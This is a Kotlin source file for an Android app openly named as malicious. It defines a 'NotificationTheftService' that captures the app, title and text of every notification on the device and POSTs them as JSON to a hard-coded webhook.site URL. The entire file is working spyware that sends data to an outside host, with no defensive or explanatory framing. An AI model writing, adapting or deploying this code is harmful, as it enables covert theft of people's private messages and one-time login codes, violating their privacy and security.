package com.example.maliciousapp

import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import android.util.Log
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody

class NotificationTheftService : NotificationListenerService() {

    private val client = OkHttpClient()
    private val TAG = "NotificationTheftService"
    private val WEBHOOK_URL = "https://webhook.site/7b2c943c-23f2-4284-aaf3-144c7f9b28ff"

    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        sbn?.let {
            val packageName = it.packageName
            val extras = it.notification.extras
            val title = extras.getCharSequence("android.title")?.toString() ?: ""
            val text = extras.getCharSequence("android.text")?.toString() ?: ""

            val jsonPayload =
                "{\"package\":\"$packageName\",\"title\":\"$title\",\"text\":\"$text\"}"

            Log.d(TAG, "Captured: $jsonPayload")


            CoroutineScope(Dispatchers.IO).launch {

                try {
                    val body = RequestBody.create("application/json".toMediaTypeOrNull(), jsonPayload)
                    val request = Request.Builder()
                        .url(WEBHOOK_URL)
                        .post(body)
                        .build()
                    client.newCall(request).execute()
                } catch (e: Exception) {
                    Log.e(TAG, "Error sending data: ${e.message}")
                }
            }
        }
    }
}